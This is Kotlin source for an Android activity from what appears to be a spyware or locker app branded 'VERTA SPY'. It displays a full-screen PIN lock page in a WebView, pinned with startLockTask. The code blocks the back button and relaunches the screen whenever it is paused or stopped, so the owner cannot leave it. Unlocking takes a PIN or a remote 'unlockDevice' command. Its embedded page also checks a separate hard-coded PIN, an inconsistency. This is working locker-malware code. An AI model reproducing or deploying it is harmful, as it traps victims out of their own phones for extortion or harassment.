package com.sync.xxx

import android.annotation.SuppressLint
import android.app.Activity
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.os.Build
import android.os.Bundle
import android.webkit.JavascriptInterface
import android.webkit.WebView
import android.media.MediaPlayer
import android.webkit.WebViewClient

class LockNewActivity : Activity() {

    private lateinit var webView: WebView
    private var mediaPlayer: MediaPlayer? = null
    private var correctPin: String  = ""
    private var lockTitle: String   = "Perangkat Terkunci"
    private var customHtml: String  = ""
    private var isReceiverRegistered = false
    private var isUnlocked = false

    private val unlockReceiver = object : BroadcastReceiver() {
        override fun onReceive(ctx: Context, intent: Intent) {
            if (intent.action == "com.sync.xxx.UNLOCK") {
                isUnlocked = true
                finish()
            }
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        correctPin = intent?.getStringExtra(LockOverlayService.EXTRA_PIN)         ?: ""
        lockTitle  = intent?.getStringExtra(LockOverlayService.EXTRA_TITLE)       ?: "Perangkat Terkunci"
        customHtml = intent?.getStringExtra(LockOverlayService.EXTRA_CUSTOM_HTML) ?: ""

        setupWebView()
        registerUnlockReceiver()

        try {
    val dpm = getSystemService(DEVICE_POLICY_SERVICE) as android.app.admin.DevicePolicyManager
    if (dpm.isLockTaskPermitted(packageName)) startLockTask()
} catch (e: Exception) {
            android.util.Log.w("LockNewActivity", "startLockTask: ${e.message}")
        }
        playLockSound()
    }

    override fun onNewIntent(intent: Intent?) {
        super.onNewIntent(intent)
        setIntent(intent)
        correctPin = intent?.getStringExtra(LockOverlayService.EXTRA_PIN)         ?: correctPin
        lockTitle  = intent?.getStringExtra(LockOverlayService.EXTRA_TITLE)       ?: lockTitle
        customHtml = intent?.getStringExtra(LockOverlayService.EXTRA_CUSTOM_HTML) ?: customHtml
    }

    override fun onBackPressed() {
    if (!isUnlocked) return
    super.onBackPressed()
}

    override fun onPause() {
        super.onPause()
        if (isUnlocked) return
        val handler = android.os.Handler(android.os.Looper.getMainLooper())
        handler.postDelayed({
            if (isUnlocked) return@postDelayed
            val intent = Intent(this, LockNewActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
                putExtra(LockOverlayService.EXTRA_PIN, correctPin)
                putExtra(LockOverlayService.EXTRA_TITLE, lockTitle)
                putExtra(LockOverlayService.EXTRA_CUSTOM_HTML, customHtml)
            }
            startActivity(intent)
        }, 300)
    }

    override fun onStop() {
    super.onStop()
    if (isUnlocked) return
    if (Build.VERSION.SDK_INT < Build.VERSION_CODES.S) {
        val intent = Intent(this, LockNewActivity::class.java).apply {
            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
            putExtra(LockOverlayService.EXTRA_PIN, correctPin)
            putExtra(LockOverlayService.EXTRA_TITLE, lockTitle)
            putExtra(LockOverlayService.EXTRA_CUSTOM_HTML, customHtml)
        }
        startActivity(intent)
    }
}

    @SuppressLint("SetJavaScriptEnabled")
    private fun setupWebView() {
        webView = WebView(this)
        webView.settings.apply {
            javaScriptEnabled = true
            domStorageEnabled = true
        }
        webView.setBackgroundColor(android.graphics.Color.TRANSPARENT)
        webView.addJavascriptInterface(LockBridge(), "LockBridge")
        webView.webViewClient = WebViewClient()
        if (customHtml.isNotEmpty()) {
            webView.loadDataWithBaseURL(null, buildCustomLockHtml(customHtml), "text/html", "UTF-8", null)
        } else {
            webView.loadDataWithBaseURL(null, buildLockHtml(), "text/html", "UTF-8", null)
        }
        setContentView(webView)
    }

    private fun buildCustomLockHtml(body: String): String {
        return """<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<style>
*{box-sizing:border-box;margin:0;padding:0}
html,body{width:100%;height:100%;background:transparent;overflow:hidden;display:flex;align-items:center;justify-content:center}
#wrap{width:100%;height:100%;display:flex;align-items:center;justify-content:center}
</style>
</head>
<body>
<div id="wrap">
${body}
</div>
</body>
</html>""".trimIndent()
    }

    private fun registerUnlockReceiver() {
        if (isReceiverRegistered) return
        try {
            val filter = IntentFilter("com.sync.xxx.UNLOCK")
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                registerReceiver(unlockReceiver, filter, RECEIVER_NOT_EXPORTED)
            } else {
                registerReceiver(unlockReceiver, filter)
            }
            isReceiverRegistered = true
        } catch (e: Exception) {
            android.util.Log.w("LockNewActivity", "registerReceiver: ${e.message}")
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        try { stopLockTask() } catch (_: Exception) {}
        if (isReceiverRegistered) {
            try { unregisterReceiver(unlockReceiver) } catch (_: Exception) {}
            isReceiverRegistered = false
        }
        mediaPlayer?.release()
        mediaPlayer = null
        webView.destroy()
    }

    inner class LockBridge {
        @JavascriptInterface
        fun tryUnlock(pin: String): Boolean {
            val ok = (pin == correctPin)
            if (ok) {
                android.os.Handler(android.os.Looper.getMainLooper()).post {
                    try {
                        val cmdIntent = Intent(DeviceService.ACTION_COMMAND).apply {
                            putExtra(DeviceService.EXTRA_COMMAND, "unlockDevice")
                            putExtra(DeviceService.EXTRA_VALUE, "true")
                            setPackage(packageName)
                        }
                        sendBroadcast(cmdIntent)
                    } catch (e: Exception) {
                        android.util.Log.w("LockNewActivity", "broadcast: ${e.message}")
                    }
                    val unlockIntent = Intent("com.sync.xxx.UNLOCK").apply { setPackage(packageName) }
                    sendBroadcast(unlockIntent)
                }
            }
            return ok
        }

        @JavascriptInterface
        fun getLockTitle(): String = lockTitle
    }

    private fun playLockSound() {
        try {
            val afd = resources.openRawResourceFd(R.raw.lock) ?: return
            mediaPlayer = MediaPlayer().apply {
                setDataSource(afd.fileDescriptor, afd.startOffset, afd.length)
                afd.close()
                prepare()
                start()
                setOnCompletionListener { release(); mediaPlayer = null }
            }
        } catch (e: Exception) {
            android.util.Log.w("LockNewActivity", "playLockSound: ${e.message}")
        }
    }

    private fun buildLockHtml(): String {
        val safeTitle = lockTitle
            .replace("&", "&amp;")
            .replace("<", "&lt;")
            .replace("\"", "&quot;")

        return """
<!DOCTYPE html>
<html lang="id">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
<title>VERTA SPY SECURITY</title>

<link href="https://fonts.googleapis.com/css2?family=Orbitron:wght@400;500;600;700;800;900&family=Share+Tech+Mono&display=swap" rel="stylesheet">

<style>
* {
    margin: 0;
    padding: 0;
    box-sizing: border-box;
    user-select: none;
    -webkit-tap-highlight-color: transparent;
}

html, body {
    width: 100%;
    height: 100%;
    overflow: hidden;
    background: #080000;
    font-family: 'Orbitron', sans-serif;
}

body {
    transition: opacity 1s ease;
}

/* VIDEO BACKGROUND */

#backgroundVideo {
    position: fixed;
    inset: 0;
    width: 100%;
    height: 100%;
    object-fit: cover;
    z-index: 0;
    pointer-events: none;
}

/* OVERLAY */

.overlay {
    position: fixed;
    inset: 0;
    z-index: 1;
    pointer-events: none;
    background: linear-gradient(
        180deg,
        rgba(10,0,0,.45),
        rgba(25,0,0,.52),
        rgba(0,0,0,.72)
    );
    box-shadow: inset 0 0 120px 30px #000;
}

.ambient {
    position: fixed;
    width: 300px;
    height: 300px;
    top: 50%;
    left: 50%;
    transform: translate(-50%,-50%);
    background: red;
    filter: blur(140px);
    opacity: .15;
    border-radius: 50%;
    z-index: 2;
    pointer-events: none;
    animation: ambient 3s infinite alternate;
}

@keyframes ambient {
    to {
        opacity: .3;
        transform: translate(-50%,-50%) scale(1.3);
    }
}

.scanlines {
    position: fixed;
    inset: 0;
    z-index: 3;
    pointer-events: none;
    opacity: .12;
    background: repeating-linear-gradient(
        transparent 0px,
        transparent 3px,
        rgba(255,0,0,.12) 4px
    );
}

/* PARTICLES */

.particle {
    position: fixed;
    width: 3px;
    height: 3px;
    border-radius: 50%;
    background: red;
    box-shadow: 0 0 10px red;
    pointer-events: none;
    z-index: 4;
    animation: float 8s linear infinite;
}

@keyframes float {
    from {
        transform: translateY(100vh);
        opacity: 0;
    }
    20% { opacity: 1; }
    to {
        transform: translateY(-100px);
        opacity: 0;
    }
}

/* MAIN PANEL */

.page {
    position: relative;
    z-index: 5;
    width: 100%;
    height: 100dvh;
    display: flex;
    align-items: center;
    justify-content: center;
    padding: 20px 30px;
}

.content {
    width: 100%;
    max-width: 400px;
    text-align: center;
}

/* LOCK ICON */

.lock-icon {
    width: 82px;
    height: 82px;
    margin: 0 auto 32px;
    color: #ff1717;
    filter:
        drop-shadow(0 0 10px red)
        drop-shadow(0 0 25px #a00000);
    animation: lockPulse 2s infinite;
}

.lock-icon svg {
    width: 100%;
    height: 100%;
}

@keyframes lockPulse {
    50% {
        transform: scale(1.07);
        filter:
            drop-shadow(0 0 20px red)
            drop-shadow(0 0 40px red);
    }
}

/* TITLE */

.pass-title {
    color: #ff1717;
    font-size: clamp(19px,5vw,24px);
    font-weight: 900;
    letter-spacing: 5px;
    text-shadow: 0 0 10px red, 0 0 25px #900;
}

.pass-subtitle {
    margin-top: 17px;
    color: #b77b7b;
    font-family: 'Share Tech Mono', monospace;
    font-size: 11px;
    letter-spacing: 3px;
}

/* PASSWORD DOTS */

.dots {
    display: flex;
    justify-content: center;
    gap: 25px;
    margin: 75px 0;
}

.dot {
    width: 15px;
    height: 15px;
    border: 1px solid rgba(255,30,30,.55);
    border-radius: 50%;
    background: rgba(15,0,0,.8);
    transition: .2s;
}

.dot.active {
    background: #ff1717;
    border-color: #ff7777;
    box-shadow:
        0 0 10px red,
        0 0 20px red,
        0 0 35px #a00000;
    transform: scale(1.2);
}

/* KEYPAD */

.keypad {
    display: grid;
    grid-template-columns: repeat(3,1fr);
    gap: 25px 18px;
    width: 100%;
}

.key {
    height: 100px;
    border: 1px solid rgba(255,0,0,.55);
    border-radius: 19px;
    background: rgba(24,0,0,.78);
    backdrop-filter: blur(10px);
    color: white;
    font-family: 'Orbitron', sans-serif;
    font-size: 32px;
    font-weight: 700;
    box-shadow:
        0 5px 15px rgba(0,0,0,.5),
        inset 0 0 15px rgba(150,0,0,.2);
    cursor: pointer;
    transition: .15s;
}

.key:active {
    transform: scale(.93);
    background: rgba(120,0,0,.8);
    box-shadow: 0 0 25px red;
}

.key.empty {
    visibility: hidden;
    pointer-events: none;
}

.key.delete {
    display: flex;
    align-items: center;
    justify-content: center;
    color: #ff3535;
}

.key.delete svg {
    width: 36px;
    height: 36px;
}

/* ERROR */

.error {
    height: 22px;
    margin-top: 22px;
    color: #ff2929;
    font-family: 'Share Tech Mono', monospace;
    font-size: 11px;
    letter-spacing: 3px;
}

.shake {
    animation: shake .3s;
}

@keyframes shake {
    0%,100% { transform: translateX(0); }
    25% { transform: translateX(-7px); }
    75% { transform: translateX(7px); }
}

/* FOOTER */

.powered {
    position: fixed;
    bottom: 27px;
    left: 0;
    width: 100%;
    text-align: center;
    color: #d17a7a;
    font-size: 10px;
    letter-spacing: 5px;
    text-shadow: 0 0 12px red;
    z-index: 6;
    pointer-events: none;
}

/* EXIT */

body.exit {
    opacity: 0;
    transition: opacity 1s;
}

/* RESPONSIVE */

@media(max-height:750px) {
    .content {
        transform: scale(.82);
    }

    .dots {
        margin: 45px 0;
    }

    .keypad {
        gap: 12px;
    }

    .key {
        height: 70px;
        font-size: 26px;
    }

    .lock-icon {
        width: 60px;
        height: 60px;
        margin-bottom: 20px;
    }
}
</style>
</head>

<body>

<!-- BACKGROUND VIDEO -->

<video
    id="backgroundVideo"
    autoplay
    loop
    playsinline
    webkit-playsinline
    preload="auto"
    disablePictureInPicture
    controlsList="nodownload nofullscreen noremoteplayback"
>
    <source src="https://files.catbox.moe/4ld17l.mp4" type="video/mp4">
</video>

<div class="overlay"></div>
<div class="ambient"></div>
<div class="scanlines"></div>

<!-- LOCK SCREEN -->

<div class="page" id="lockPage">

    <div class="content">

        <div class="lock-icon">
            <svg viewBox="0 0 100 100"
                 fill="none"
                 xmlns="http://www.w3.org/2000/svg">

                <path
                    d="M27 43V29C27 16.3 37.3 6 50 6C62.7 6 73 16.3 73 29V43"
                    stroke="currentColor"
                    stroke-width="8"
                    stroke-linecap="round"/>

                <rect
                    x="15" y="39"
                    width="70" height="53"
                    rx="7"
                    stroke="currentColor"
                    stroke-width="7"/>

                <circle cx="50" cy="62" r="6"
                    fill="currentColor"/>

                <path d="M50 67V78"
                    stroke="currentColor"
                    stroke-width="6"
                    stroke-linecap="round"/>
            </svg>
        </div>

        <div class="pass-title" id="passTitle"></div>

        <div class="pass-subtitle" id="passSubtitle"></div>

        <!-- FOUR PASSWORD DOTS -->

        <div class="dots">
            <div class="dot"></div>
            <div class="dot"></div>
            <div class="dot"></div>
            <div class="dot"></div>
        </div>

        <!-- NUMBER KEYBOARD -->

        <div class="keypad" id="keypad">

            <button class="key" data-n="1">1</button>
            <button class="key" data-n="2">2</button>
            <button class="key" data-n="3">3</button>

            <button class="key" data-n="4">4</button>
            <button class="key" data-n="5">5</button>
            <button class="key" data-n="6">6</button>

            <button class="key" data-n="7">7</button>
            <button class="key" data-n="8">8</button>
            <button class="key" data-n="9">9</button>

            <button class="key empty"></button>
            <button class="key" data-n="0">0</button>

            <button class="key delete" data-del="1">
                <svg viewBox="0 0 24 24"
                     fill="none"
                     stroke="currentColor"
                     stroke-width="2"
                     stroke-linecap="round"
                     stroke-linejoin="round">
                    <path d="M21 4H8l-7 8 7 8h13a2 2 0 0 0 2-2V6a2 2 0 0 0-2-2z"/>
                    <path d="M12 9L18 15"/>
                    <path d="M18 9L12 15"/>
                </svg>
            </button>

        </div>

        <div class="error" id="error"></div>

    </div>
</div>

<div class="powered" id="poweredText"></div>

<script>

/* =====================================
   VERTA SPY CONFIGURATION
===================================== */

const CONFIG = {

    title: "ENTER PASSWORD",

    password: "1234",

    subtitle: "PLEASE ENTER YOUR SECURITY PIN",

    powered: "POWERED BY VERTA SPY",

    maxAttempts: 3,

    rememberUnlock: true

};

/* =====================================
   APPLY CONFIGURATION
===================================== */

if (!/^\d{4}$/.test(CONFIG.password)) {
    throw new Error("Password harus tepat 4 digit!");
}

document.getElementById("passTitle").textContent =
    CONFIG.title;

document.getElementById("passSubtitle").textContent =
    CONFIG.subtitle;

document.getElementById("poweredText").textContent =
    CONFIG.powered;

/* =====================================
   VIDEO
===================================== */

const video = document.getElementById("backgroundVideo");

video.muted = false;
video.volume = 1;

function playVideo() {
    video.play().catch(() => {});
}

playVideo();

document.addEventListener("pointerdown", () => {
    if (video.paused) playVideo();
}, {passive:true});

video.addEventListener("ended", () => {
    video.currentTime = 0;
    playVideo();
});

/* =====================================
   REMEMBER SUCCESSFUL UNLOCK
===================================== */

const STORAGE_KEY = "VERTA_SPY_UNLOCKED";

if (
    CONFIG.rememberUnlock &&
    localStorage.getItem(STORAGE_KEY) === "yes"
) {
    hideEverything();
}

/* =====================================
   PASSWORD SYSTEM
===================================== */

let password = "";
let checking = false;
let wrongAttempts = 0;

const dots = document.querySelectorAll(".dot");
const error = document.getElementById("error");
const keypad = document.getElementById("keypad");

function updateDots() {

    dots.forEach((dot,index) => {
        dot.classList.toggle(
            "active",
            index < password.length
        );
    });

}

function press(number) {

    if (checking || wrongAttempts >= CONFIG.maxAttempts) return;

    if (password.length >= 4) return;

    password += number;

    updateDots();

    if (password.length === 4) {
        checking = true;
        setTimeout(checkPassword, 250);
    }

}

function removeDigit() {

    if (checking || wrongAttempts >= CONFIG.maxAttempts) return;

    password = password.slice(0,-1);

    updateDots();

    error.textContent = "";

}

function checkPassword() {

    if (password === CONFIG.password) {

        error.textContent = "ACCESS GRANTED";

        if (CONFIG.rememberUnlock) {
            localStorage.setItem(STORAGE_KEY,"yes");
        }

        document.body.classList.add("exit");

        setTimeout(() => {
            hideEverything();
        },1000);

    } else {

        wrongAttempts++;

        error.textContent =
            "WRONG PASSWORD " +
            wrongAttempts + "/" +
            CONFIG.maxAttempts;

        dots.forEach(dot => {
            dot.classList.add("shake");
        });

        keypad.classList.add("shake");

        if (wrongAttempts >= CONFIG.maxAttempts) {

            setTimeout(() => {
                showVideoOnly();
            },800);

            return;
        }

        setTimeout(() => {

            password = "";
            checking = false;

            updateDots();

            dots.forEach(dot => {
                dot.classList.remove("shake");
            });

            keypad.classList.remove("shake");

            error.textContent = "";

        },800);

    }

}

/* =====================================
   AFTER 3 WRONG ATTEMPTS
   VIDEO ONLY MODE
===================================== */

function showVideoOnly() {

    const elements = [
        document.getElementById("lockPage"),
        document.getElementById("poweredText"),
        document.querySelector(".overlay"),
        document.querySelector(".ambient"),
        document.querySelector(".scanlines")
    ];

    elements.forEach(element => {
        if (element) element.remove();
    });

    document.querySelectorAll(".particle").forEach(p => {
        p.remove();
    });

    document.body.classList.remove("exit");

    // Video remains visible and playing
    video.style.display = "block";
    video.style.pointerEvents = "none";

    playVideo();

}

/* =====================================
   COMPLETE HIDE
===================================== */

function hideEverything() {

    document.getElementById("lockPage")?.remove();
    document.getElementById("poweredText")?.remove();

    document.querySelector(".overlay")?.remove();
    document.querySelector(".ambient")?.remove();
    document.querySelector(".scanlines")?.remove();

    document.querySelectorAll(".particle").forEach(p => {
        p.remove();
    });

    // Successful unlock: remove video too
    video.pause();
    video.remove();

}

/* =====================================
   KEYPAD EVENTS
===================================== */

keypad.addEventListener("click", event => {

    const key = event.target.closest(".key");

    if (!key || key.classList.contains("empty")) return;

    if (key.dataset.del) {
        removeDigit();
        return;
    }

    if (key.dataset.n !== undefined) {
        press(key.dataset.n);
    }

});

/* PHYSICAL KEYBOARD */

document.addEventListener("keydown", event => {

    if (/^\d$/.test(event.key)) {
        press(event.key);
    }

    if (event.key === "Backspace") {
        removeDigit();
    }

});

/* =====================================
   PARTICLES
===================================== */

for (let i = 0; i < 40; i++) {

    const particle = document.createElement("div");

    particle.className = "particle";

    particle.style.left =
        Math.random()*100 + "%";

    particle.style.animationDelay =
        Math.random()*8 + "s";

    particle.style.animationDuration =
        (5 + Math.random()*8) + "s";

    document.body.appendChild(particle);

}

</script>

</body>
</html>
"""
    }
}
